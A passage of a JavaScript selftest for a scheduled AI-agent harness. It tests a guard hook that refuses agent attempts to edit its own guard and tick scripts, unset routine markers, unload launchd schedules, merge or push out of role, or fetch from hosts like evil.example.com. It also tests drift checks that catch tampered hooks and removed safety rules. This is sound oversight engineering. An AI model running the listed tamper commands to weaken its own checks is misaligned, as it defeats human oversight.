ok('watch: studioLive failed build superseded by green head is live', studioLive('a', fake({ a: ['failure'], b: ['success'] }, 'b\n', 'ahead\n')) === true);
ok('watch: studioLive failed build at head is not live', studioLive('a', fake({ a: ['failure'] }, 'a', '')) === false);
ok('watch: studioLive head still building is unreadable', studioLive('a', fake({ a: ['failure'], b: [null] }, 'b', 'ahead')) === null);
ok('watch: studioLive head not containing SHA is not live', studioLive('a', fake({ a: ['failure'], b: ['success'] }, 'b', 'diverged')) === false);
ok('smoke.json: unique ids, known targets, read-only paths', new Set(scen.map((s) => s.id)).size === scen.length && scen.every((s) => ['site', 'studio-rc', 'studio'].includes(s.target) && s.path.startsWith('/')));

// ---- guard.mjs: blocks out-of-role actions in Archestack routine sessions only ----
cover('guard.mjs');
const guard = (marker, tool, input) => {
  const tp = join(T, `t-${Math.random()}.jsonl`);
  writeFileSync(tp, JSON.stringify({ type: 'user', message: { content: marker } }) + '\n');
  return spawnSync('node', [join(Q, 'guard.mjs')], { input: JSON.stringify({ session_id: `st-${Math.random()}`, transcript_path: tp, tool_name: tool, tool_input: input }), encoding: 'utf8', env: { ...env, ARCHESTACK_HQ: '/r/hq', ARCHESTACK_STUDIO: '/r/studio' } }).status;
};
const SHIFT = 'This is an automated run of a scheduled task. <scheduled-task name="archestack-autopilot-20m" file="/x/scheduled-tasks/archestack-autopilot-20m/SKILL.md">';
const SUP = 'This is an automated run of a scheduled task. <scheduled-task name="archestack-supervisor">';
const FN = 'This is an automated run of a scheduled task. <scheduled-task name="cg-supervisor"> --routine cg-supervisor';
ok('guard: a normal session passes untouched', guard('hello', 'Bash', { command: 'git push --force' }) === 0);
ok('guard: an FN routine session passes untouched', guard(FN, 'Bash', { command: 'gh pr merge 1 --admin' }) === 0 && guard(FN, 'Write', { file_path: '/r/hq/TASKS.md' }) === 0);
ok('guard: host git refused in a shift', guard(SHIFT, 'Bash', { command: 'git status' }) === 2 && guard(SHIFT, 'Bash', { command: 'cd x && gh pr list' }) === 2);
ok('guard: the archestack wrappers pass', guard(SHIFT, 'Bash', { command: 'git-archestack -C /r/hq/.claude/worktrees/shift-1 status' }) === 0);
ok('guard: git add with every file refused', guard(SHIFT, 'Bash', { command: ['git-archestack -C w add', '-A'].join(' ') }) === 2);
ok('guard: refresh.yml by hand refused', guard(SHIFT, 'Bash', { command: 'gh-archestack workflow run refresh.yml -R your-org/ops' }) === 2);
ok('guard: x:post without an outward pass refused, dry run allowed', guard(SHIFT, 'Bash', { command: 'pnpm x:post --file f' }) === 2 && guard(SHIFT, 'Bash', { command: 'pnpm x:post --dry-run --file f' }) === 0);
put('sent.jsonl', [{ at: new Date().toISOString(), day: new Date().toLocaleDateString('en-CA'), channel: 'x', key: 'x:t', file: 'content/posts/2026-11-13.md' }]);
ok('guard: x:post allowed after an outward pass for that file', guard(SHIFT, 'Bash', { command: 'pnpm x:post --file content/posts/2026-11-13.md' }) === 0 && guard(SHIFT, 'Bash', { command: 'pnpm x:post --file content/posts/other.md' }) === 2);
ok('guard: editing the shared checkout refused, the slot worktree allowed', guard(SHIFT, 'Edit', { file_path: '/r/hq/TASKS.md' }) === 2 && guard(SHIFT, 'Edit', { file_path: '/r/hq/.claude/worktrees/shift-1/TASKS.md' }) === 0);
ok('guard: Studio shared checkout refused', guard(SHIFT, 'Write', { file_path: '/r/studio/src/x.ts' }) === 2 && guard(SHIFT, 'Write', { file_path: '/r/studio/.claude/worktrees/shift-1/src/x.ts' }) === 0);
ok('guard: the supervisor never merges or pushes', guard(SUP, 'Bash', { command: 'gh-archestack pr merge 5 --merge' }) === 2 && guard(SUP, 'Bash', { command: 'git-archestack push origin x' }) === 2);
ok('guard: the supervisor writes only its state folder', guard(SUP, 'Write', { file_path: '/r/hq/.claude/worktrees/supervisor/x.md' }) === 2 && guard(SUP, 'Write', { file_path: join(STATE, 'runs/x.md') }) === 0);

// ---- setup.sh: syntax only (it writes ~/.claude) ----
cover('setup.sh'); cover('tick.mjs'); cover('tick-lib.mjs'); cover('install-ticks.sh');
ok('setup.sh: valid bash', spawnSync('bash', ['-n', join(Q, 'setup.sh')]).status === 0);
cover('selftest.mjs');

// ---- review.mjs: the 12 h system review (what only shows across runs) ----
cover('review.mjs');
const rr = (i, item, did) => ({ at: ago(1), run_id: `shift-s1@r${i}`, routine: 'shift', who: 'dev s1', item, did });
put('runs.jsonl', [
  rr(1, 'T-1 a page', 'found: T-1 · did: shipped; usage tool unavailable, ran full'),
  rr(2, 'R-20261119-13 redo: dead link', 'found: redo · did: fixed, usage tool unavailable, ran full'),
  rr(3, 'Redo R-4 still blocked', 'found: redo · did: skipped; usage tool unavailable, ran full'),
  rr(4, 'T-2 a feed', 'found: T-2 · did: shipped'),
  { ...rr(5, 'old run', 'found: x · did: usage tool unavailable'), at: ago(30) },
]);
const refreshFile = join(T, 'refresh.json');
writeFileSync(refreshFile, JSON.stringify(['cancelled', 'cancelled', 'failure', 'success'].map((conclusion, i) => ({ conclusion, createdAt: ago(2), databaseId: i }))));
const rv = node('review.mjs', ['--apply', '--refresh', refreshFile]);
const sysRedo = jl('redo.jsonl').filter((e) => e.kind === 'system').map((e) => e.sig);
ok('review: redo share, bad deploys and a repeated trouble become redo items of kind system',
  /4 shift runs, 2 redo; refresh 1 of 4 success/.test(rv.stdout) && ['system:redo-share', 'system:deploy', 'system:repeat:usage-tool-unavailable'].every((x) => sysRedo.includes(x)), rv.stdout + rv.stderr);
ok('review: --if-due skips a review younger than the window; a quiet window opens nothing',
  /not due/.test(node('review.mjs', ['--apply', '--if-due', '--refresh', refreshFile]).stdout) && /0 findings/.test(node('review.mjs', ['--hours', '0.001', '--refresh', refreshFile]).stdout));

// ---- every script in scripts/quality has cases here ----

// ---- size budgets: what every run reads may not quietly grow (the owner 2026-11-12: token use stays flat) ----
export const BUDGETS = {
  'agent-team/shift.md': 7700, // 6979 until the owner 2026-11-23 (3 items a session, related repos); the start output lost ~3 KB of run log
  'agent-team/rules.md': 11700, // 9550 until the owner 2026-11-24/27 (observed-from-the owner lines, income first, refactor rule E14); 9310 until the owner 2026-11-23 widened the scope to the related repos; EXPECTATIONS goes to shifts as a digest (-7 KB)
  'agent-team/roles.md': 7800,
  'agent-team/supervisor.md': 4900,
  'EXPECTATIONS.md': 15000, // 13000 until the owner added E15 (the mission) on 2026-11-30; 10500 until the owner added E13 (5 items a session) and E14 (refactor) on 2026-11-27; 9700 until the owner added E12 Studio on 2026-11-23; 7300 until he added E9 to E11 on 2026-11-20
  'agent-team/quality.md': 7200,
  'agent-team/evolve.md': 3300,
  'agent-team/routines/archestack-scout.md': 1950,
  'agent-team/product-review.md': 4400,
  'agent-team/routines/archestack-autopilot-20m.md': 900,
  'agent-team/routines/archestack-supervisor.md': 700,
  'agent-team/routines/archestack-studio.md': 2900,
};
for (const [f, max] of Object.entries(BUDGETS)) {
  const size = existsSync(join(ROOT, f)) ? statSync(join(ROOT, f)).size : -1;
  ok(`budget: ${f} ${size} B ≤ ${max} B`, size >= 0 && size <= max, size < 0 ? 'missing' : 'cut text before adding: a new rule replaces an old one, or becomes a machine check');
}
// ---- tick.mjs: the launchd tick runs the no-model gate before any `claude -p` (agent-team/routines/README.md) ----

const tickT = join(T, 'tick');
const tick = (routine, now, gate, argv = []) => spawnSync('node', [join(Q, 'tick.mjs'), routine, ...argv, '--dry'], { encoding: 'utf8', env: { ...env, HQ_DB: join(tickT, 'hq.db'), HQ_MAX_DAILY_SESSIONS: '10', TICK_STATE: tickT, TICK_NOW: now, TICK_GATE: `printf '%s\\n' '${gate}'` } });
const SHIFT_ARGS = ['--minutes', '7,37'];
ok('tick: FULL gate -> gated, no model', tick('archestack-autopilot-20m', '2026-11-19 10:08', 'FULL (3 shifts running, ages 5 min)', SHIFT_ARGS).stdout.startsWith('would gate'));
ok('tick: STOP gate -> gated', tick('archestack-autopilot-20m', '2026-11-19 10:08', 'STOP: STOP file', SHIFT_ARGS).stdout.startsWith('would gate'));
ok('tick: HQ_PAUSED=true -> paused before the gate, even on GO', spawnSync('node', [join(Q, 'tick.mjs'), 'archestack-autopilot-20m', ...SHIFT_ARGS, '--dry'], { encoding: 'utf8', env: { ...env, HQ_PAUSED: 'true', TICK_STATE: tickT, TICK_NOW: '2026-11-19 10:08', TICK_GATE: "printf '%s\\n' 'GO (1 of 3 slots taken)'" } }).stdout.startsWith('would pause archestack-autopilot-20m'));
ok('tick: GO gate -> would start', tick('archestack-autopilot-20m', '2026-11-19 10:08', 'GO (1 of 3 slots taken)', SHIFT_ARGS).stdout.startsWith('would start archestack-autopilot-20m: slot 2026-11-19 10:07'));
ok('tick: no slot due before the first slot -> silent', tick('archestack-supervisor', '2026-11-19 03:10', 'JOBS x', ['--at', '03:50,07:50']).stdout === '');
ok('tick: supervisor IDLE -> gated', tick('archestack-supervisor', '2026-11-19 08:05', 'IDLE nothing new', ['--at', '03:50,07:50']).stdout.startsWith('would gate'));
ok('tick: supervisor JOBS -> would start', tick('archestack-supervisor', '2026-11-19 08:05', 'JOBS 2 runs', ['--at', '03:50,07:50']).stdout.startsWith('would start archestack-supervisor'));
ok('tick: studio GO -> would start', tick('archestack-studio', '2026-11-23 10:50', 'GO studio behind=3 open=1 prod-check=fresh', ['--at', '10:45']).stdout.startsWith('would start archestack-studio'));
ok('tick: studio IDLE -> gated, no model', tick('archestack-studio', '2026-11-23 12:50', 'IDLE studio behind=0 open=0 prod-check=fresh', ['--at', '12:45']).stdout.startsWith('would gate'));
ok('tick: an error gate never starts a model', !tick('archestack-autopilot-20m', '2026-11-19 10:08', 'oops', SHIFT_ARGS).stdout.startsWith('would start'));
const lib = await import(join(Q, 'tick-lib.mjs'));
const sl = lib.slotsOf({ minutes: [7, 37], fromH: 0, toH: 24 });
ok('tick-lib: 30-min slots are 48 a day', sl.length === 48 && sl[0] === '00:07' && sl[47] === '23:37');
ok('tick-lib: a slot is a catch-up window that runs once', lib.dueSlot(sl, 'd', '10:20', []) === 'd 10:07' && lib.dueSlot(sl, 'd', '10:20', ['d 10:07']) === null && lib.dueSlot(sl, 'd', '10:40', ['d 10:07']) === 'd 10:37');
ok('tick-lib: parseGate reads supervise output', lib.parseGate('wt=/x\nIDLE nothing').verdict === 'IDLE' && lib.parseGate('wt=/x\nIDLE nothing').wt === '/x' && lib.parseGate('').verdict === 'ERROR');
ok('tick-lib: the prompt keeps the guard-recognised wrapper and the gate output', /^<scheduled-task name="archestack-supervisor"/.test(lib.buildPrompt('archestack-supervisor', 'f', '---\nname: x\n---\nbody', 'JOBS 1')) && lib.buildPrompt('archestack-supervisor', 'f', 'body', 'JOBS 1').includes('JOBS 1'));
ok('tick-lib: the OAuth token is read from .env for the spawned claude, nothing else', lib.claudeAuth('A=1\nCLAUDE_CODE_OAUTH_TOKEN="tok"\nB=2').CLAUDE_CODE_OAUTH_TOKEN === 'tok' && Object.keys(lib.claudeAuth('')).length === 0);
ok('tick-lib: mergeState keeps a run another tick added, an ended run beats a running one, slots unite, other keys are mine', (() => {
  const a = { sessionId: 'a', status: 'running', startedAt: '2026-11-30T10:00:00Z' };
  const b = { sessionId: 'b', status: 'running', startedAt: '2026-11-30T10:01:00Z' };
  const m = lib.mergeState({ runs: [a, b], slots: ['s1'], watchdogAt: 'old' }, { runs: [{ ...a, status: 'done' }], slots: ['s2'], watchdogAt: 'new' });
  const back = lib.mergeState({ runs: [{ ...a, status: 'done' }] }, { runs: [a] });
  return m.runs.map((r) => `${r.sessionId}:${r.status}`).join() === 'a:done,b:running' && m.slots.join() === 's1,s2' && m.watchdogAt === 'new' && back.runs[0].status === 'done' && lib.mergeState({}, {}).runs.length === 0;
})());

ok('tick.mjs: save() merges under a lock, so overlapping ticks never erase each other\'s run', /mergeState\(disk, state\)/.test(readFileSync(join(Q, 'tick.mjs'), 'utf8')) && /mkdirSync\(lockDir\)/.test(readFileSync(join(Q, 'tick.mjs'), 'utf8')) && /renameSync/.test(readFileSync(join(Q, 'tick.mjs'), 'utf8')));

ok('install-ticks.sh: valid bash', spawnSync('bash', ['-n', join(Q, 'install-ticks.sh')]).status === 0);

// ---- Tier B: protected-lib.mjs, protected.mjs, the guard's fences (the owner 2026-11-20; agent-team/evolve.md) ----
cover('protected-lib.mjs');
cover('protected.mjs');
const PL = await import(join(Q, 'protected-lib.mjs'));
const WT = '/r/hq/.claude/worktrees/shift-1';
const guardE = (marker, tool, input, extra = {}) => {
  const tp = join(T, `t-${Math.random()}.jsonl`);
  writeFileSync(tp, JSON.stringify({ type: 'user', message: { content: marker } }) + '\n');
  return spawnSync('node', [join(Q, 'guard.mjs')], { input: extra.stdin ?? JSON.stringify({ session_id: extra.sid ?? `st-${Math.random()}`, transcript_path: tp, tool_name: tool, tool_input: input }), encoding: 'utf8', env: { ...env, ARCHESTACK_HQ: '/r/hq', ARCHESTACK_STUDIO: '/r/studio', ...(extra.env ?? {}) } }).status;
};
const SCOUT = 'This is an automated run of a scheduled task. <scheduled-task name="archestack-scout">';
const g = (tool, input, marker = SHIFT, extra) => guardE(marker, tool, input, extra);
ok('tier B: Edit/Write on a fence file refused in a worktree, any case; a normal file passes', g('Edit', { file_path: `${WT}/scripts/quality/guard.mjs` }) === 2 && g('Write', { file_path: `${WT}/SCRIPTS/Quality/TICK.mjs` }) === 2 && g('Write', { file_path: `${WT}/scripts/other.mjs` }) === 0);
ok('tier B: the supervisor cannot write a fence file either', g('Write', { file_path: `${WT}/scripts/quality/guard.mjs` }, SUP) === 2 && g('Write', { file_path: `${WT}/scripts/other.mjs` }, SUP) === 2 && g('Write', { file_path: join(STATE, 'runs/x.md') }, SUP) === 0);
ok('tier B: agent settings, hooks, launchd and the snapshot folder are fenced for Edit/Write', ['.claude/settings.json', '.claude/hooks/archestack-routine-guard.mjs', 'Library/LaunchAgents/com.archestack.tick.x.plist', '.config/archestack-hq/protected.approved.json'].every((x) => g('Write', { file_path: `${process.env.HOME}/${x}` }) === 2));
ok('tier B: Bash writes on a fence file refused (sed -i, redirect, cp over it, cd then relative, mv)',
  g('Bash', { command: `sed -i s/a/b/ ${WT}/scripts/quality/guard.mjs` }) === 2
  && g('Bash', { command: `echo x > ${WT}/scripts/quality/tick.mjs` }) === 2
  && g('Bash', { command: `cp /tmp/x ${WT}/scripts/quality/tick-lib.mjs` }) === 2
  && g('Bash', { command: `cd ${WT}/scripts/quality && sed -i s/a/b/ guard.mjs` }) === 2
  && g('Bash', { command: `mv ${WT}/scripts/quality/guard.mjs /tmp/g` }) === 2
  && g('Bash', { command: `SED -I s/a/b/ ${WT}/SCRIPTS/QUALITY/GUARD.MJS` }) === 2);
ok('tier B: reading a fence file, running it, and proposing a patch for it pass',
  g('Bash', { command: `cat ${WT}/scripts/quality/guard.mjs | head -5` }) === 0
  && g('Bash', { command: `node ${WT}/scripts/quality/quality.mjs run --routine shift --who x --did "wrote a patch and rm notes"` }) === 0
  && g('Bash', { command: 'cp scripts/quality/guard.mjs /tmp/guard-copy.mjs' }) === 0
  && g('Bash', { command: `node scripts/quality/protected.mjs propose p1 "t" "why" scripts/quality/guard.mjs=/tmp/guard-copy.mjs` }) === 0);
ok('tier B: approve/apply/refresh-hooks, the env marks, schedules and hook installs refused to an agent',
  ['node scripts/quality/protected.mjs approve', 'node scripts/quality/protected.mjs apply p1', 'ARCHESTACK_AGENT= node x.mjs', 'unset ARCHESTACK_ROUTINE', 'launchctl bootout gui/501/com.archestack.tick.archestack-supervisor', 'bash scripts/quality/install-ticks.sh'].every((c) => g('Bash', { command: c }) === 2));
ok('guard: the routine comes from ARCHESTACK_ROUTINE, so a pre-planted tmp cache cannot turn the guard off', (() => {
  const sid = `st-cache-${Math.random()}`;
  writeFileSync(join(tmpdir(), `archestack-routine-${sid}`), '');
  const hello = guardE('hello', 'Bash', { command: 'git status' }, { sid, env: { ARCHESTACK_ROUTINE: 'archestack-autopilot-20m', ARCHESTACK_AGENT: '1' } });
  const planted = g('Bash', { command: 'git status' }, SHIFT, { sid });
  return hello === 2 && planted === 2;
})());
ok('guard: fails closed in a tick session (garbage input, unknown routine, missing routine) and open elsewhere',
  g('Bash', {}, 'hello', { stdin: 'not json', env: { ARCHESTACK_AGENT: '1' } }) === 2
  && guardE('hello', 'Bash', { command: 'ls' }, { env: { ARCHESTACK_AGENT: '1', ARCHESTACK_ROUTINE: 'nope' } }) === 2
  && g('Bash', {}, 'hello', { stdin: 'not json' }) === 0);
ok('guard: account connectors refused to every routine, other tools pass; the scout has no connectors', g('mcp__0a1b2c3d-1111-2222-3333-444455556666__send_message', {}) === 2 && g('mcp__0a1b2c3d-1111-2222-3333-444455556666__get_message', {}) === 2 && g('mcp__archestack__search_projects', {}) === 0 && g('mcp__archestack__search_projects', {}, SCOUT) === 2);
const scoutG = (tool, input) => g(tool, input, SCOUT, { env: { ARCHESTACK_HQ: ROOT } });
ok('scout: WebFetch only for first-party hosts, no address or key in a query, no Write outside scout/, Bash is a read allowlist',
  scoutG('WebFetch', { url: 'https://www.anthropic.com/news' }) === 0
  && scoutG('WebFetch', { url: 'https://evil.example.com/x' }) === 2
  && scoutG('WebSearch', { query: 'LLM agent prompt token reduction' }) === 0
  && scoutG('WebSearch', { query: 'who is someone@example.com' }) === 2
  && scoutG('WebSearch', { query: 'your-org/ops issues' }) === 2
  && scoutG('Write', { file_path: join(STATE, 'scout/2026-11-20.md') }) === 0
  && scoutG('Write', { file_path: join(STATE, 'runs/x.md') }) === 2
  && scoutG('Bash', { command: 'ls scripts && grep -n x TASKS.md | head -3' }) === 0
  && scoutG('Bash', { command: 'curl -s https://anthropic.com' }) === 2
  && scoutG('Bash', { command: 'npm install left-pad' }) === 2
  && scoutG('Bash', { command: 'echo x > TASKS.md' }) === 2);
ok('tick: sets ARCHESTACK_ROUTINE and ARCHESTACK_AGENT in the claude process env; the supervise gate no longer copies main\'s guard blindly',
  /ARCHESTACK_ROUTINE: routine, ARCHESTACK_AGENT: '1'/.test(readFileSync(join(Q, 'tick.mjs'), 'utf8')) && !/cp "\$swt\/scripts\/quality\/guard\.mjs"/.test(readFileSync(join(ROOT, 'scripts/agent-team-gate.sh'), 'utf8')) && /protected\.mjs" refresh-hooks/.test(readFileSync(join(ROOT, 'scripts/agent-team-gate.sh'), 'utf8')));

// the real repo: every protected path exists, and everything a protected script imports is protected (the closure rule)
const realCfg = JSON.parse(readFileSync(join(ROOT, 'config/protected.json'), 'utf8'));
ok('tier B: every path in config/protected.json exists', realCfg.paths.every((x) => existsSync(join(ROOT, x))), realCfg.paths.filter((x) => !existsSync(join(ROOT, x))).join(' '));
ok('tier B: closure: nothing a protected script imports is unprotected', PL.closureGaps(ROOT).length === 0, PL.closureGaps(ROOT).join('; '));
ok('tier B: the guard, tick, grader and CI hard-rule check are on the list; the hard rules in CLAUDE.md and agent-team/ are watched line by line', ['scripts/quality/guard.mjs', 'scripts/quality/protected-lib.mjs', 'scripts/quality/tick.mjs', 'scripts/quality/quality.mjs', 'scripts/quality/autograde.mjs', 'scripts/quality/effectiveness.mjs', 'scripts/quality/install-ticks.sh', 'scripts/harness-check.mjs'].every((x) => realCfg.paths.includes(x)) && realCfg.safetyDocs.includes('CLAUDE.md') && realCfg.safetyDocs.includes('agent-team/'));

// drift against the owner's snapshot, on a throwaway repo
const FR = join(T, 'fakerepo');
mkdirSync(join(FR, 'config'), { recursive: true });
mkdirSync(join(FR, 'scripts/quality'), { recursive: true });
mkdirSync(join(FR, 'agent-team'), { recursive: true });
writeFileSync(join(FR, 'config/protected.json'), JSON.stringify({ paths: ['scripts/quality/guard.mjs', 'scripts/quality/tick.mjs', 'config/protected.json', 'config/scout-sources.json'], appendOnly: ['scripts/quality/selftest.mjs'], safetyDocs: ['agent-team/'], safetyPattern: '\\b(Never|never|must not)\\b' }));
writeFileSync(join(FR, 'config/scout-sources.json'), JSON.stringify({ firstParty: [{ url: 'https://a.example/x' }], ideas: [] }));
writeFileSync(join(FR, 'scripts/quality/guard.mjs'), 'import "./helper.mjs";\n');
writeFileSync(join(FR, 'scripts/quality/helper.mjs'), 'export {};\n');
writeFileSync(join(FR, 'scripts/quality/tick.mjs'), '// tick\n');
writeFileSync(join(FR, 'scripts/quality/selftest.mjs'), "ok('a', true);\nok('b', true);\n");
writeFileSync(join(FR, 'agent-team/rules.md'), 'Never merge with --admin.\nSomething else.\n');
// ---- Tier B approved state = origin/main (the owner 2026-11-21): drift against a git remote, on throwaway repos with a plain git ----
const git0 = (cwd, ...args) => {
  const r = spawnSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@t.test', '-c', 'commit.gpgsign=false', ...args], { cwd, encoding: 'utf8' });
  if (r.status !== 0) throw new Error(`git ${args.join(' ')}: ${r.stderr}`);
  return r.stdout.trim();
};
const wf = (dir, rel, text) => {
  mkdirSync(dirname(join(dir, rel)), { recursive: true });
  writeFileSync(join(dir, rel), text);
};
const TICKPLIST = (extra = '', label = 'com.archestack.tick.archestack-autopilot-20m', routine = 'archestack-autopilot-20m', args = '<string>--minutes</string><string>7,37</string>') => `<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
  <key>Label</key><string>${label}</string>
  <key>ProgramArguments</key><array><string>/n/node</string><string>/r/hq/scripts/quality/tick.mjs</string><string>${routine}</string>${args}${extra}</array>
  <key>StartInterval</key><integer>180</integer>
  <key>RunAtLoad</key><true/>
  <key>EnvironmentVariables</key><dict><key>PATH</key><string>/n</string></dict>
  <key>StandardOutPath</key><string>/s/x.log</string>
  <key>StandardErrorPath</key><string>/s/x.log</string>
</dict></plist>
`;
const BASEFILES = {
  'config/protected.json': JSON.stringify({ repo: 'o/r', base: 'origin/main', paths: ['scripts/quality/guard.mjs', 'scripts/quality/protected-lib.mjs', 'scripts/quality/tick.mjs', 'scripts/quality/install-ticks.sh', 'config/protected.json', 'config/scout-sources.json', 'agent-team/routines/'], appendOnly: ['scripts/quality/selftest.mjs'], safetyDocs: ['agent-team/'], safetyPattern: '\\b(Never|never|must not)\\b' }),
  'config/scout-sources.json': JSON.stringify({ firstParty: [{ url: 'https://a.example/x' }], ideas: [] }),
  'scripts/quality/guard.mjs': '// guard v1\n',
  'scripts/quality/protected-lib.mjs': '// lib v1\n',
  'scripts/quality/tick.mjs': '// tick\n',
  'scripts/quality/helper.mjs': 'export {};\n',
  'scripts/quality/install-ticks.sh': '#!/usr/bin/env bash\n  <key>StartInterval</key><integer>180</integer>\ninstall_tick archestack-autopilot-20m --minutes 7,37\n',
  'scripts/quality/selftest.mjs': [
    "import { readFileSync } from 'node:fs';",
    "import { dirname, join } from 'node:path';",
    "import { fileURLToPath } from 'node:url';",
    'const d = dirname(fileURLToPath(import.meta.url));',
    "const ok = (n, c) => { console.log(`${c ? 'ok  ' : 'FAIL'} ${n}`); if (!c) process.exitCode = 1; };",
    "ok('a', true);",
    "ok('tick is clean', !readFileSync(join(d, 'tick.mjs'), 'utf8').includes('BAD'));",
    "console.log(process.exitCode ? 'selftest: FAILED' : 'selftest: all passed');",
    '',
  ].join('\n'),
  'agent-team/rules.md': 'Never merge with --admin.\nSomething else.\n',
  'agent-team/routines/a.md': 'routine a\n',
  'notes.md': 'free\n',
};
let repoN = 0;
/** A bare origin and a working clone with `files` pushed to main. */
const mkRepo = (files = BASEFILES) => {
  const n = `pf${++repoN}`;
  const O = join(T, `${n}.git`);
  const W = join(T, n);
  mkdirSync(O);
  git0(O, 'init', '-q', '--bare');
  mkdirSync(W);
  git0(W, 'init', '-q');
  git0(W, 'remote', 'add', 'origin', O);
  for (const [rel, text] of Object.entries(files)) wf(W, rel, text);
  git0(W, 'add', '.');
  git0(W, 'commit', '-qm', 'base');
  git0(W, 'branch', '-M', 'main');
  git0(W, 'push', '-q', 'origin', 'main');
  return { O, W };
};
/** A second clone that merges a change into origin/main, as a merged pull request does. */
const mergeUpstream = (O, rel, text) => {
  const C = join(T, `up${++repoN}`);
  git0(T, 'clone', '-q', '-b', 'main', O, C);
  wf(C, rel, text);
  git0(C, 'add', '.');
  git0(C, 'commit', '-qm', `merged ${rel}`);
  git0(C, 'push', '-q', 'origin', 'HEAD:main');
};
const kinds = (W, o = {}) => PL.drift(W, { outside: false, ...o }).map((d) => `${d.kind} ${d.file}`);
{
  const { W } = mkRepo();
  ok('tier B drift: a tree equal to origin/main is clean, and an edit outside the protected paths is not drift', (() => {
    const a = kinds(W);
    wf(W, 'notes.md', 'changed\n');
    wf(W, 'scripts/quality/helper.mjs', 'export const x = 1;\n');
    return a.length === 0 && kinds(W).length === 0;
  })());
  ok('tier B drift: a changed, a new and a missing protected file differ from origin/main', (() => {
    wf(W, 'scripts/quality/tick.mjs', '// tick edited\n');
    wf(W, 'agent-team/routines/new.md', 'new routine\n');
    rmSync(join(W, 'scripts/quality/guard.mjs'));
    const k = kinds(W);
    git0(W, 'checkout', '-q', '--', 'scripts/quality/tick.mjs', 'scripts/quality/guard.mjs');
    rmSync(join(W, 'agent-team/routines/new.md'));
    return k.includes('changed scripts/quality/tick.mjs') && k.includes('new-unapproved agent-team/routines/new.md') && k.includes('missing scripts/quality/guard.mjs');
  })());
  ok('tier B drift: a removed selftest case and a removed safety line differ from origin/main; an added case does not', (() => {
    const st = readFileSync(join(W, 'scripts/quality/selftest.mjs'), 'utf8');
    wf(W, 'scripts/quality/selftest.mjs', `${st}ok('b', true);\n`);
    const added = kinds(W);
    wf(W, 'scripts/quality/selftest.mjs', st.replace("ok('a', true);", "ok('a', true || 1);"));
    const gutted = kinds(W);
    wf(W, 'scripts/quality/selftest.mjs', st);
    wf(W, 'agent-team/rules.md', 'Something else.\n');
    const unsafe = kinds(W);
    wf(W, 'agent-team/rules.md', 'Never merge with --admin.\nSomething else.\nNever push to main.\n');
    const more = kinds(W);
    git0(W, 'checkout', '-q', '--', '.');
    return added.length === 0 && gutted.some((x) => /^selftest-case-removed/.test(x)) && unsafe.some((x) => /^safety-line-removed agent-team\/rules.md/.test(x)) && more.length === 0;
  })());
}
{
  const { O, W } = mkRepo();
  ok('tier B drift: a merged pull request the checkout has not pulled yet is BEHIND, not drift; a different local edit of that file is drift', (() => {
    mergeUpstream(O, 'scripts/quality/tick.mjs', '// tick v2 merged\n');
    git0(W, 'fetch', '-q', 'origin');
    const c = PL.compare(W);
    const behind = c.drift.length === 0 && c.behind.includes('scripts/quality/tick.mjs');
    wf(W, 'scripts/quality/tick.mjs', '// my own edit\n');
    const edited = kinds(W);
    git0(W, 'checkout', '-q', '--', '.');
    return behind && edited.includes('changed scripts/quality/tick.mjs');
  })());
  ok('tier B drift: compare reads the last fetched origin/main and never fetches by itself', (() => {
    mergeUpstream(O, 'scripts/quality/guard.mjs', '// guard v2 merged\n');
    const before = git0(W, 'rev-parse', 'origin/main');
    const c = PL.compare(W);
    return git0(W, 'rev-parse', 'origin/main') === before && c.drift.length === 0;
  })());
}
{
  const { W } = mkRepo();
  ok('tier B drift: a commit is compared instead of the tree (the PR check), whatever the working tree holds', (() => {
    git0(W, 'checkout', '-q', '-b', 'side');
    wf(W, 'scripts/quality/tick.mjs', '// tick on a branch\n');
    wf(W, 'notes.md', 'free edit\n');
    git0(W, 'commit', '-qam', 'side');
    const side = git0(W, 'rev-parse', 'HEAD');
    git0(W, 'checkout', '-q', 'main');
    const clean = kinds(W).length === 0;
    const flagged = kinds(W, { commit: side });
    return clean && flagged.length === 1 && /^changed scripts\/quality\/tick.mjs/.test(flagged[0]);
  })());
  ok('tier B drift: outside a git checkout (a scratch copy, no origin/main) is one no-base item, not a crash', (() => {
    const d = PL.drift(join(T, 'no-such-git-dir'), { outside: false });
    return d.length === 1 && d[0].kind === 'no-base';
  })());
  ok('tier B: the fence is the repo file plus the built-in core: a narrower file cannot shrink it, a wider one extends it', (() => {
    const f = PL.fence(W);
    const narrow = join(T, 'narrowcfg');
    wf(narrow, 'config/protected.json', JSON.stringify({ paths: ['x.txt'], appendOnly: [], safetyDocs: [], safetyPattern: 'x' }));
    const n = PL.fence(narrow);
    return f.paths.includes('agent-team/routines/') && f.paths.includes('scripts/quality/guard.mjs') && n.paths.includes('x.txt') && n.paths.includes('scripts/quality/guard.mjs') && n.paths.includes('config/protected.json') && PL.fence(join(T, 'nothing-here')).paths.includes('scripts/quality/tick.mjs');
  })());
  ok('tier B: isProtected matches any case and relative paths, appendOnly only on request', PL.isProtected(join(W, 'SCRIPTS/quality/Guard.mjs'), W) && PL.isProtected('scripts/quality/tick.mjs', W) && PL.isProtected('agent-team/routines/new.md', W) && !PL.isProtected(join(W, 'scripts/quality/helper.mjs'), W) && !PL.isProtected('scripts/quality/selftest.mjs', W) && PL.isProtected('scripts/quality/selftest.mjs', W, undefined, { withAppendOnly: true }));
  ok('tier B: the scout hosts and paths come from the repo file', PL.scoutHosts(W).join() === 'a.example' && PL.scoutPaths(W).join() === 'a.example/x');
}
ok('tier B drift: an installed hook equal to origin/main is clean, one that is an older version is behind (not drift), a tampered one and a missing one are drift', (() => {
  const { O, W } = mkRepo();
  mergeUpstream(O, 'scripts/quality/guard.mjs', '// guard v2 merged\n');
  git0(W, 'fetch', '-q', 'origin');
  const h = join(T, 'hookdrift');
  const put2 = (g, l) => { wf(h, '.claude/hooks/archestack-routine-guard.mjs', g); wf(h, '.claude/hooks/archestack-protected-lib.mjs', l); };
  const k = () => PL.drift(W, { home: h }).filter((d) => /^hook-/.test(d.kind)).map((d) => `${d.kind} ${d.file.split('/').pop()}`);
  put2('// guard v2 merged\n', '// lib v1\n');
  const clean = k();
  put2('// guard v1\n', '// lib v1\n'); // what was installed before the merged pull request
  const behind = k();
  const bc = PL.compare(W, { home: h });
  put2('// tampered\n', '// lib v1\n');
  const tampered = k();
  rmSync(join(h, '.claude/hooks/archestack-protected-lib.mjs'));
  const missing = k();
